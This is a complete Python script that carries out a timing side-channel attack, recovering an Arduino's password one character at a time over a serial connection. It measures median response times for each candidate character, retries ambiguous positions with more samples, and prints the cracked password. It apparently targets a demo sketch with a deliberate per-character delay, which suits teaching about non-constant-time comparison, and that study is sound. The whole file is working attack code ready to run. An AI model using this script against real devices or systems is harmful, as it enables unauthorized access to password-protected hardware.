#!/usr/bin/env python3
"""attack.py — recover the Arduino's password one character at a time from response timing.

Requires:  pip install pyserial
Run:       python attack.py            (edit PORT first)
"""

import statistics
import string
import sys
import time

import serial

# ---------------- config ----------------
PORT = "COM17"          # Windows: "COM3" (check Arduino IDE > Tools > Port)
BAUD = 115200
CHARSET = string.ascii_lowercase + string.digits
SAMPLES = 5                    # timings per guess; median kills USB jitter
PASSWORD_LEN = 4               # must match SECRET_LEN on the board
PAD = "#"                      # filler char NOT in CHARSET, keeps every guess full length
STEP_DELAY_MS = 1             # must match the sketch; used to judge if a winner is clear
MAX_RETRIES = 3                # re-measure a position with more samples if it's ambiguous


def open_serial():
    ser = serial.Serial(PORT, BAUD, timeout=2)
    time.sleep(2)              # opening the port resets the Mega; wait for the bootloader
    ser.reset_input_buffer()
    return ser


def time_guess(ser, guess):
    """Send one guess, return (elapsed_ms, accepted)."""
    ser.reset_input_buffer()
    payload = (guess + "\n").encode()
    t0 = time.perf_counter_ns()
    ser.write(payload)
    reply = ser.readline()
    t1 = time.perf_counter_ns()
    if not reply:
        raise TimeoutError(f"no reply for guess {guess!r}")
    return (t1 - t0) / 1e6, reply.strip() == b"1"


def median_time(ser, guess, samples=SAMPLES):
    """Median response time over several tries, plus whether the guess was ever accepted."""
    times, accepted = [], False
    for _ in range(samples):
        t, ok = time_guess(ser, guess)
        times.append(t)
        accepted |= ok
    return statistics.median(times), accepted


def crack_position(ser, known):
    """Find the next character after `known`. Returns (char, accepted)."""
    samples = SAMPLES
    for attempt in range(MAX_RETRIES + 1):
        results = []
        for c in CHARSET:
            guess = (known + c).ljust(PASSWORD_LEN, PAD)
            t, ok = median_time(ser, guess, samples)
            if ok:
                return c, True     # full password accepted — done
            results.append((t, c))

        results.sort(reverse=True)
        (t1, best), (t2, runner_up) = results[0], results[1]
        gap = t1 - t2
        print(f"  pos {len(known)}: best {best!r} {t1:.2f} ms, "
              f"next {runner_up!r} {t2:.2f} ms, gap {gap:.2f} ms")

        if gap >= STEP_DELAY_MS * 0.5:
            return best, False
        samples *= 2
        print(f"  ambiguous, retrying with {samples} samples")

    print("  still ambiguous — taking best guess")
    return best, False


def crack_password(ser):
    known = ""
    while len(known) < PASSWORD_LEN:
        c, accepted = crack_position(ser, known)
        known += c
        print(f"[+] {known}{PAD * (PASSWORD_LEN - len(known))}")
        if accepted:
            return known
    # sanity check the final answer
    _, ok = median_time(ser, known, 1)
    return known if ok else None


def main():
    try:
        ser = open_serial()
    except serial.SerialException as e:
        sys.exit(f"can't open {PORT}: {e}")

    with ser:
        base, _ = median_time(ser, PAD * PASSWORD_LEN)
        print(f"baseline (all wrong): {base:.2f} ms")
        start = time.time()
        pw = crack_password(ser)
        elapsed = time.time() - start

    if pw:
        print(f"\n[!] password: {pw}   ({elapsed:.1f} s)")
    else:
        print(f"\n[-] failed after {elapsed:.1f} s — try more SAMPLES or a bigger STEP_DELAY_MS")


if __name__ == "__main__":
    main()
